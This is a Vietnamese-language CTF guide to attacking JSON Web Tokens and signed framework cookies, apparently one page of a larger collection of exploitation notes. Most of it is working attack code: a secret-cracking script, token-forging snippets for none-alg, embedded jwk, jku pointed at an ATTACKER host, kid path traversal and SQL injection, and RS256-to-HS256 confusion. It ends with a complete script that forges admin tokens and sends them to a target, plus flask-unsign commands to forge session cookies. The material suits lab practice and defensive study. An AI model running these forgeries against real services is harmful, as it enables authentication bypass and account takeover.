# JWT (JSON Web Token)

JWT là một chuỗi gồm ba phần ngăn cách bởi dấu chấm: `header.payload.chữ_ký`. Server dùng nó để nhớ "bạn là ai" mà không cần lưu phiên đăng nhập. Payload chỉ được **mã hoá base64url chứ không được mã hoá bí mật**, ai cũng đọc và sửa được. Thứ duy nhất ngăn bạn sửa `"role":"user"` thành `"role":"admin"` là chữ ký. Vì vậy mọi kỹ thuật tấn công JWT đều xoay quanh một câu hỏi: **làm sao để server chấp nhận chữ ký của mình?**

![Cấu trúc một JWT](hinh-anh/cau-truc-jwt.svg)

> **Môi trường đã chạy thử:** Python 3.12 với PyJWT 2.15 và cryptography, các hàm kiểm tra chữ ký mô phỏng những lỗi hay gặp trong bài CTF, và flask-unsign với Flask 3 cho phần cookie Flask. Mọi đoạn code trong trang đều đã chạy. Mục [Lấy flag](#lấy-flag) chạy trên một ứng dụng Flask thật có năm endpoint mắc năm lỗi khác nhau, trang quản trị trả flag thật cho token có quyền admin.

## Mục lục

- [Hiểu nhanh lỗ hổng](#hiểu-nhanh-lỗ-hổng)
- [Dấu hiệu nhận biết](#dấu-hiệu-nhận-biết)
- [Đọc nội dung một JWT](#đọc-nội-dung-một-jwt)
- [Thứ tự thử nhanh](#thứ-tự-thử-nhanh)
- [Server không kiểm tra chữ ký](#server-không-kiểm-tra-chữ-ký)
- [Thuật toán none](#thuật-toán-none)
- [Bẻ khoá bí mật HS256](#bẻ-khoá-bí-mật-hs256)
- [Nhúng khoá của bạn vào header jwk](#nhúng-khoá-của-bạn-vào-header-jwk)
- [Trỏ header jku về máy của bạn](#trỏ-header-jku-về-máy-của-bạn)
- [Lợi dụng header kid](#lợi-dụng-header-kid)
- [Nhầm lẫn thuật toán: RS256 thành HS256](#nhầm-lẫn-thuật-toán-rs256-thành-hs256)
- [Lỗi trong nội dung payload](#lỗi-trong-nội-dung-payload)
- [Cookie có chữ ký nhưng không phải JWT](#cookie-có-chữ-ký-nhưng-không-phải-jwt)
- [Khi không thấy kết quả](#khi-không-thấy-kết-quả)
- [Lấy flag](#lấy-flag)
- [Công cụ](#công-cụ)
- [Luyện tập](#luyện-tập)
- [Tham khảo](#tham-khảo)

## Hiểu nhanh lỗ hổng

Một JWT điển hình:

```text
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoidXNlciJ9.<chữ ký>
```

Giải mã hai phần đầu:

```json
{"alg":"HS256","typ":"JWT"}
{"user":"guest","role":"user"}
```

**Header** cho biết cách ký (`alg`) và đôi khi cả khoá nào được dùng (`kid`, `jwk`, `jku`). **Payload** là dữ liệu về bạn. **Chữ ký** được tính từ hai phần trên bằng khoá bí mật của server.

Có hai kiểu ký chính:

| Thuật toán | Khoá | Ý nghĩa với người tấn công |
|---|---|---|
| `HS256` (HMAC) | Một khoá bí mật dùng chung để ký và kiểm tra | Đoán được khoá là ký được token tuỳ ý |
| `RS256`, `ES256` | Khoá riêng để ký, khoá công khai để kiểm tra | Khoá công khai thường lấy được, nhưng không dùng để ký được, trừ khi server mắc lỗi |

Điều đáng sợ là phần header, **thứ quyết định cách kiểm tra chữ ký, lại do chính bạn gửi lên**. Nhiều lỗ hổng xảy ra vì server tin vào header này.

## Dấu hiệu nhận biết

- Chuỗi bắt đầu bằng `eyJ` (là `{"` sau khi mã hoá base64) và có đúng **hai dấu chấm**.
- Nằm trong header `Authorization: Bearer ...`, hoặc cookie tên `token`, `jwt`, `access_token`, `session`.
- Có **năm phần** (bốn dấu chấm) thì đó là JWE, tức token đã được mã hoá thật sự. Bạn không đọc hay sửa được nếu không có khoá.

## Đọc nội dung một JWT

Mở DevTools, tab Console, dán đoạn sau (thay `t` bằng token của bạn):

```js
t = "eyJ...";
t.split(".").slice(0, 2).map(p => JSON.parse(atob(p.replace(/-/g, "+").replace(/_/g, "/"))))
```

Hoặc dùng thao tác "JWT Decode" của CyberChef, hay tab JSON Web Token trong Burp (extension JWT Editor).

## Thứ tự thử nhanh

1. Sửa payload, **giữ nguyên chữ ký**. Vẫn được chấp nhận nghĩa là server không kiểm tra chữ ký.
2. Đổi `alg` thành `none` và xoá chữ ký.
3. Nếu là `HS256`: bẻ khoá bí mật **offline** bằng danh sách mật khẩu.
4. Nếu là `RS256`: thử nhúng khoá qua `jwk`, `jku`, rồi thử nhầm lẫn thuật toán.
5. Có `kid` trong header: thử path traversal và SQL injection trong `kid`.
6. Xem lại payload: có trường nào như `role`, `isAdmin`, `exp` mà server dùng sai cách không.

## Server không kiểm tra chữ ký

Lỗi đơn giản nhất và gặp nhiều hơn bạn nghĩ: lập trình viên dùng hàm **giải mã** thay vì hàm **kiểm tra**. Ví dụ `jwt.decode()` của thư viện `jsonwebtoken` (Node.js) chỉ đọc payload, không hề kiểm tra chữ ký. Với PyJWT, lỗi tương tự là truyền `options={"verify_signature": False}`.

Cách thử: sửa payload (ví dụ `"user":"guest"` thành `"user":"admin"`), mã hoá lại, ghép với header và chữ ký cũ rồi gửi đi.

## Thuật toán none

Chuẩn JWT có một thuật toán tên `none`, nghĩa là "token này không có chữ ký". Thư viện cũ hoặc code tự viết có thể chấp nhận nó.

```text
Header {"alg":"none","typ":"JWT"}  ->  eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0
Token:  eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.<payload đã sửa>.
```

- **Giữ dấu chấm ở cuối**: token vẫn phải có ba phần, chỉ là phần chữ ký rỗng.
- Nếu server chặn đúng chữ `none`, thử `None`, `NONE`, `nOnE`. Code chặn kiểu `if alg == "none"` sẽ bỏ sót các biến thể này, trong khi thư viện bên dưới vẫn hiểu.

## Bẻ khoá bí mật HS256

Với `HS256`, bạn có sẵn mọi thứ để kiểm tra một khoá có đúng hay không: header, payload và chữ ký. Vì vậy bạn đoán khoá **trên máy mình**, không gửi request nào tới server cả.

```bash
hashcat -a 0 -m 16500 token.txt danh-sach-mat-khau.txt
john --format=HMAC-SHA256 --wordlist=danh-sach-mat-khau.txt token.txt
```

Không cài được hashcat hay john thì dùng script Python nhỏ này (đã chạy thử):

```python
import base64, hashlib, hmac, sys
token = sys.argv[1]
header_payload, sig = token.rsplit(".", 1)
sig = base64.urlsafe_b64decode(sig + "=" * (-len(sig) % 4))
for line in open(sys.argv[2], encoding="utf-8", errors="ignore"):
    key = line.rstrip("\r\n").encode()
    if hmac.new(key, header_payload.encode(), hashlib.sha256).digest() == sig:
        print("Tim thay khoa:", key.decode()); break
else:
    print("Khong co khoa nao dung")
```

Chạy: `python crack.py "eyJ..." danh-sach-mat-khau.txt`.

Danh sách nên thử: `secret`, `your-256-bit-secret` và `a-string-secret-at-least-256-bits-long` (khoá mẫu trên trang jwt.io bản cũ và bản mới, bị copy vào code rất nhiều), `changeme`, `password`, tên bài, tên ứng dụng. Danh sách `jwt.secrets.list` của Wallarm tổng hợp hàng nghìn khoá JWT bị lộ trong thực tế.

Có khoá rồi thì ký token mới:

```python
import jwt
print(jwt.encode({"user": "admin", "role": "admin"}, "your-256-bit-secret", algorithm="HS256"))
```

## Nhúng khoá của bạn vào header jwk

Header `jwk` cho phép đính kèm luôn khoá công khai vào token. Server cấu hình sai sẽ dùng chính khoá này để kiểm tra, tức là bạn tự ký rồi tự đưa khoá để kiểm tra chữ ký của mình.

```python
import json, jwt
from cryptography.hazmat.primitives.asymmetric import rsa

khoa = rsa.generate_private_key(public_exponent=65537, key_size=2048)
jwk = json.loads(jwt.algorithms.RSAAlgorithm.to_jwk(khoa.public_key()))
jwk["kid"] = "khoa-cua-toi"
token = jwt.encode({"sub": "administrator"}, khoa, algorithm="RS256",
                   headers={"kid": "khoa-cua-toi", "jwk": jwk})
print(token)
```

Trong Burp, extension JWT Editor làm được việc này bằng vài cú nhấp: tạo khoá RSA mới, rồi chọn Attack, Embedded JWK.

## Trỏ header jku về máy của bạn

Header `jku` là một URL trỏ tới danh sách khoá công khai (JWK Set). Nếu server tải khoá từ bất kỳ URL nào trong header, bạn dựng một tệp JSON trên máy của mình:

```python
print(json.dumps({"keys": [jwk]}))      # jwk lấy từ đoạn code ở mục trên
```

Đặt nội dung này ở một địa chỉ server tải được (máy riêng, dịch vụ nhận request, hoặc exploit server của lab), rồi ký token với header `{"alg":"RS256","kid":"khoa-cua-toi","jku":"https://ATTACKER/jwks.json"}`.

Server chỉ cho phép một số tên miền? Thử các cách vượt quen thuộc với URL: `https://tenmien-hop-le.com@ATTACKER/`, `https://tenmien-hop-le.com.ATTACKER/`, hoặc một open redirect trên chính tên miền hợp lệ. Xem thêm ở [SSRF](../SSRF/README.md).

## Lợi dụng header kid

`kid` (key ID) cho server biết nên dùng khoá nào. Nếu giá trị này được dùng để **đọc tệp** hay **truy vấn cơ sở dữ liệu** mà không kiểm tra, bạn chọn được khoá:

**Path traversal tới tệp rỗng:**

```json
{"alg": "HS256", "typ": "JWT", "kid": "../../../../../../../dev/null"}
```

`/dev/null` không có nội dung, nên khoá là chuỗi rỗng. Ký token bằng khoá rỗng là xong. Nếu công cụ không cho dùng khoá rỗng (JWT Editor chẳng hạn), hãy dùng khoá là **một byte null**, viết dạng base64 là `AA==`. Kiểm thử cho thấy chữ ký HMAC với khoá rỗng và với khoá một byte null là **giống hệt nhau**, vì HMAC tự đệm khoá bằng các byte 0.

**Path traversal tới tệp bạn biết nội dung:** trỏ `kid` tới một tệp tĩnh mà bạn tải về được, ví dụ một tệp CSS hay JavaScript của chính trang web, rồi dùng nội dung tệp đó làm khoá.

**SQL injection trong kid:** nếu server tìm khoá bằng câu truy vấn kiểu `SELECT key FROM keys WHERE kid='...'`:

```json
{"alg": "HS256", "typ": "JWT", "kid": "x' UNION SELECT 'abc'-- -"}
```

Câu truy vấn trả về `abc`, server dùng nó làm khoá. Bạn ký token bằng khoá `abc`.

## Nhầm lẫn thuật toán: RS256 thành HS256

Đây là kỹ thuật kinh điển nhất. Server dùng RS256 và có sẵn một khoá công khai để kiểm tra. Nếu code viết kiểu "đọc `alg` từ header rồi kiểm tra bằng khoá đã cấu hình", bạn đổi `alg` thành `HS256`. Server sẽ dùng **khoá công khai** làm khoá bí mật HMAC. Mà khoá công khai thì ai cũng có, nên bạn ký được token.

**Bước 1: lấy khoá công khai.** Thử các đường dẫn `/.well-known/jwks.json`, `/jwks.json`, `/.well-known/openid-configuration` (xem trường `jwks_uri`), hoặc tìm tệp `public.pem` lộ ra trong mã nguồn. Nếu không tìm được, khoá công khai RSA có thể được **tính ngược từ hai token** bất kỳ bằng công cụ offline như `sig2n` của PortSwigger.

**Bước 2: đổi JWK sang PEM và ký.** Thư viện PyJWT từ chối dùng khoá PEM làm khoá HMAC, nên ta tự tính HMAC:

```python
import base64, hashlib, hmac, json, jwt
from cryptography.hazmat.primitives import serialization

jwk_cong_khai = {"kty": "RSA", "e": "AQAB", "n": "..."}      # dán JWK lấy được ở bước 1
pub = jwt.algorithms.RSAAlgorithm.from_jwk(json.dumps(jwk_cong_khai))
pem = pub.public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo)

def b64url(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def ky_hs256(payload, khoa_bi_mat):
    header = b64url(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    body = b64url(json.dumps(payload, separators=(",", ":")).encode())
    chu_ky = hmac.new(khoa_bi_mat, f"{header}.{body}".encode(), hashlib.sha256).digest()
    return f"{header}.{body}.{b64url(chu_ky)}"

print(ky_hs256({"sub": "administrator"}, pem))
```

**Bước 3: nếu chưa được, thử các biến thể của khoá.** HMAC so sánh từng byte, nên khoá của bạn phải giống **y hệt** chuỗi server đang dùng. Kiểm thử cho thấy chỉ cần thiếu dấu xuống dòng ở cuối tệp PEM là chữ ký đã bị từ chối. Hãy thử:

- PEM có và không có dấu xuống dòng ở cuối: `pem` và `pem.rstrip(b"\n")`.
- Hai định dạng PEM: `PublicFormat.SubjectPublicKeyInfo` (bắt đầu bằng `BEGIN PUBLIC KEY`) và `PublicFormat.PKCS1` (bắt đầu bằng `BEGIN RSA PUBLIC KEY`).

## Lỗi trong nội dung payload

Chữ ký đúng nhưng server dùng payload sai cách:

- **Không kiểm tra `exp`**: token cũ đã hết hạn vẫn dùng được.
- **Trường quyền nằm ngay trong token**: `"role"`, `"isAdmin"`, `"admin": false`. Kết hợp với bất kỳ kỹ thuật nào ở trên để đổi thành quyền cao nhất.
- **Hai trường định danh**: ví dụ server kiểm tra quyền theo `sub` nhưng hiển thị dữ liệu theo `username`.
- **Dùng chung khoá giữa nhiều dịch vụ**: token lấy từ một trang phụ (môi trường thử nghiệm, ứng dụng khác của cùng công ty) vẫn được trang chính chấp nhận.
- **Token nằm ở hai nơi**: server kiểm tra token trong header nhưng lại đọc người dùng từ cookie, hoặc ngược lại.

## Cookie có chữ ký nhưng không phải JWT

Nhiều framework cũng ký cookie theo cách tương tự JWT. Nguyên tắc giống hệt: biết được khoá bí mật là tạo được cookie tuỳ ý.

| Framework | Nhận diện | Bạn cần |
|---|---|---|
| Flask | `eyJ...` + `.` + mốc thời gian + `.` + chữ ký, hoặc bắt đầu bằng `.eJ` (đã nén) | `SECRET_KEY` |
| Express (`cookie-signature`) | `s:<giá trị>.<chữ ký>`, thường thấy dạng mã hoá URL `s%3A...` | Khoá trong `cookie-parser` hoặc `express-session` |
| Django | `<dữ liệu>:<mốc thời gian>:<chữ ký>` | `SECRET_KEY` |
| Laravel | Bắt đầu bằng `eyJpdiI6` (cookie đã mã hoá) | `APP_KEY` |

Với Flask, công cụ offline `flask-unsign` làm trọn ba việc (đã chạy thử):

```bash
flask-unsign --decode --cookie 'eyJ1c2VyIjoiZ3Vlc3QifQ.axqUCA.aVLA125SGvb1fAN6b3dMPgIHy08'
flask-unsign --unsign --cookie 'eyJ1c2VyIjoiZ3Vlc3QifQ.axqUCA.aVLA125SGvb1fAN6b3dMPgIHy08' --wordlist danh-sach.txt --no-literal-eval
flask-unsign --sign --cookie "{'user': 'admin'}" --secret 'matkhau123'
```

Lần lượt là: đọc nội dung cookie, đoán khoá bí mật trên máy của bạn (không gửi request nào), và ký cookie mới với nội dung bạn muốn.

Khoá bí mật cũng hay bị lộ qua đường khác: đọc tệp `.env`, `config.py`, `settings.py` bằng [Path Traversal](../Path-Traversal-LFI/README.md), hoặc lộ trong lịch sử git.

## Khi không thấy kết quả

- Token có năm phần: đó là JWE, đã mã hoá thật sự. Hãy tìm lỗ hổng ở chỗ khác.
- Đổi bất cứ thứ gì cũng bị từ chối: thư viện có thể đang kiểm tra đúng cách. Thử bẻ khoá offline lâu hơn với danh sách lớn hơn, hoặc tìm cách đọc khoá bằng lỗ hổng khác.
- Có `jku` hoặc `x5u` mà server không tải: có thể server chỉ cho phép tên miền của nó. Tìm open redirect hoặc chỗ upload tệp trên chính tên miền đó.
- Kiểm tra xem có token thứ hai không (refresh token, cookie khác). Đôi khi token phụ được kiểm tra lỏng hơn.

## Lấy flag

Ký được token mới vẫn chưa phải là xong. Bạn còn phải sửa **đúng trường quyền** và gửi token tới **đúng trang** đang giữ flag. Script dưới đây làm trọn chuỗi đó: đọc token khách của bạn, đổi `role` thành `admin`, ký lại theo một trong năm lỗi, rồi gửi tới trang quản trị. Token được gửi kèm cả trong cookie `token` lẫn header `Authorization`, để bạn khỏi phải đoán server đọc chỗ nào.

```python
import base64, hashlib, hmac, json, sys
import requests

URL_ADMIN = sys.argv[1]       # trang chứa flag, ví dụ http://target/admin
TOKEN = sys.argv[2]           # token khách bạn nhận được sau khi đăng nhập
KIEU = sys.argv[3]            # none, hs256, kid, nham hoặc jwk
KHOA = sys.argv[4] if len(sys.argv) > 4 else ""   # khoá đã bẻ được, hoặc URL tới jwks.json


def b64e(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def b64d(s):
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def ky(header, payload, khoa):
    dau = b64e(json.dumps(header, separators=(",", ":")).encode()) + "." + \
          b64e(json.dumps(payload, separators=(",", ":")).encode())
    if header["alg"].lower() == "none":
        return dau + "."                                  # giữ dấu chấm cuối, chữ ký rỗng
    return dau + "." + b64e(hmac.new(khoa, dau.encode(), hashlib.sha256).digest())


h, p, _ = TOKEN.split(".")
header, payload = json.loads(b64d(h)), json.loads(b64d(p))
print("Payload gốc:", payload)
payload["role"] = "admin"     # sửa đúng trường quyền của bài: role, admin, isAdmin, user, sub...
header.pop("jwk", None)

if KIEU == "none":
    token = ky({"alg": "none", "typ": "JWT"}, payload, b"")
elif KIEU == "hs256":         # đã bẻ được khoá bí mật
    token = ky({**header, "alg": "HS256"}, payload, KHOA.encode())
elif KIEU == "kid":           # kid trỏ tới /dev/null nên khoá là chuỗi rỗng
    token = ky({**header, "alg": "HS256", "kid": "../../../../../../dev/null"}, payload, b"")
elif KIEU == "nham":          # RS256 thành HS256: khoá HMAC là khoá công khai dạng PEM
    from cryptography.hazmat.primitives import serialization
    import jwt
    jwk = requests.get(KHOA, timeout=10).json()["keys"][0]
    pub = jwt.algorithms.RSAAlgorithm.from_jwk(json.dumps(jwk))
    pem = pub.public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo)
    token = ky({**header, "alg": "HS256"}, payload, pem)
elif KIEU == "jwk":           # tự tạo khoá RSA rồi nhúng khoá công khai vào header jwk
    import jwt
    from cryptography.hazmat.primitives.asymmetric import rsa
    k = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    jwk = json.loads(jwt.algorithms.RSAAlgorithm.to_jwk(k.public_key()))
    token = jwt.encode(payload, k, algorithm="RS256", headers={"kid": header.get("kid", "k"), "jwk": jwk})
else:
    sys.exit("KIEU phải là none, hs256, kid, nham hoặc jwk")

print("Token mới:", token)
r = requests.get(URL_ADMIN, cookies={"token": token},
                 headers={"Authorization": "Bearer " + token}, timeout=10)
print(r.status_code, r.text[:500])
```

Cài thư viện bằng `pip install requests pyjwt cryptography`, rồi chạy theo lỗi bạn đoán server mắc phải:

```bash
python jwt_lay_flag.py http://target/admin "eyJ..." none
python jwt_lay_flag.py http://target/admin "eyJ..." hs256 secret123
python jwt_lay_flag.py http://target/admin "eyJ..." kid
python jwt_lay_flag.py http://target/admin "eyJ..." nham http://target/.well-known/jwks.json
python jwt_lay_flag.py http://target/admin "eyJ..." jwk
```

| Chế độ | Server mắc lỗi gì | Script làm gì |
|---|---|---|
| `none` | Chấp nhận `alg: none` | Header `{"alg":"none"}`, chữ ký rỗng, giữ dấu chấm cuối |
| `hs256` | Khoá bí mật yếu | Ký HS256 bằng khoá bạn đã bẻ được bằng [script ở mục trên](#bẻ-khoá-bí-mật-hs256) |
| `kid` | Dùng `kid` làm đường dẫn tệp khoá | Trỏ `kid` tới `/dev/null`, ký bằng khoá rỗng |
| `nham` | Nhầm RS256 thành HS256 | Tải `jwks.json`, đổi khoá công khai sang PEM, dùng PEM làm khoá HMAC |
| `jwk` | Tin khoá nhúng trong header | Tạo khoá RSA mới, nhúng khoá công khai vào `jwk`, ký RS256 |

Kết quả thử trên ứng dụng Flask: cả năm chế độ đều nhận về `200` kèm flag. Với `hs256`, script bẻ khoá ở mục trên tìm ra `secret123` trong một danh sách mật khẩu nhỏ trước, rồi mới ký. Đối chứng: ký bằng một khoá sai thì server trả `401 Token khong hop le: Signature verification failed`, tức lab không hề dễ dãi.

Hai chỗ thường phải sửa trước khi chạy:

- **Trường quyền.** Giải mã token khách trước (dòng `Payload gốc` script in ra), xem quyền nằm ở trường nào: `role`, `admin`, `isAdmin`, `is_admin`, `user`, `sub`, `level`. Có bài kiểm tra theo tên người dùng (`"sub": "administrator"`) chứ không có trường quyền riêng.
- **Trang giữ flag.** Thường là `/admin`, `/flag`, `/api/flag`, `/dashboard`. Đọc mã JavaScript của trang để tìm đường dẫn API mà giao diện giấu đi với người dùng thường.

**Cookie Flask** đi theo đúng chuỗi đó, chỉ khác công cụ (đã chạy thử, trang quản trị trả flag):

```bash
flask-unsign --decode --cookie 'eyJ1c2VyIjoiZ3Vlc3QifQ.ayUgXA.JWskRDPiqXt8cpzbpaoFWdAK3Ec'
flask-unsign --unsign --cookie 'eyJ1c2VyIjoiZ3Vlc3QifQ.ayUgXA.JWskRDPiqXt8cpzbpaoFWdAK3Ec' --wordlist danh-sach.txt --no-literal-eval
flask-unsign --sign --cookie "{'user': 'admin'}" --secret changeme
curl -s -b "session=COOKIE_MỚI" http://target/admin
```

Ba dòng đầu lần lượt in `{'user': 'guest'}`, `b'changeme'` (khoá bí mật, tìm ra sau 5 lần thử với một danh sách 5 mật khẩu) và cookie mới. Dòng cuối gửi cookie mới tới trang quản trị. Việc dò khoá chạy hoàn toàn trên máy bạn, không gửi request nào tới server.

## Công cụ

| Công cụ | Dùng để |
|---|---|
| Burp, extension JWT Editor | Xem, sửa, ký lại token, tạo khoá, tấn công `jwk` và nhầm lẫn thuật toán |
| CyberChef | Các thao tác "JWT Decode", "JWT Sign", "JWT Verify" |
| hashcat (`-m 16500`), john | Bẻ khoá HS256 trên máy của bạn |
| jwt_tool | Dùng chế độ sửa token (`-T`) và ký lại, không dùng các chế độ quét tự động |
| flask-unsign | Đọc, đoán khoá, ký cookie Flask |
| sig2n (PortSwigger) | Tính khoá công khai RSA từ hai token |

## Luyện tập

- [PortSwigger Web Security Academy: JWT attacks](https://portswigger.net/web-security/jwt) (8 lab, đủ mọi kỹ thuật trong trang này).
- Root-Me: nhóm bài JWT (giới thiệu, khoá yếu, khoá công khai, header injection...).

## Tham khảo

- [PayloadsAllTheThings: JSON Web Token](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/JSON%20Web%20Token)
- [PortSwigger: JWT attacks](https://portswigger.net/web-security/jwt)
- [HackTricks: JWT Vulnerabilities](https://hacktricks.wiki/en/pentesting-web/hacking-jwt-json-web-tokens.html)
- [RFC 7519: JSON Web Token](https://datatracker.ietf.org/doc/html/rfc7519)
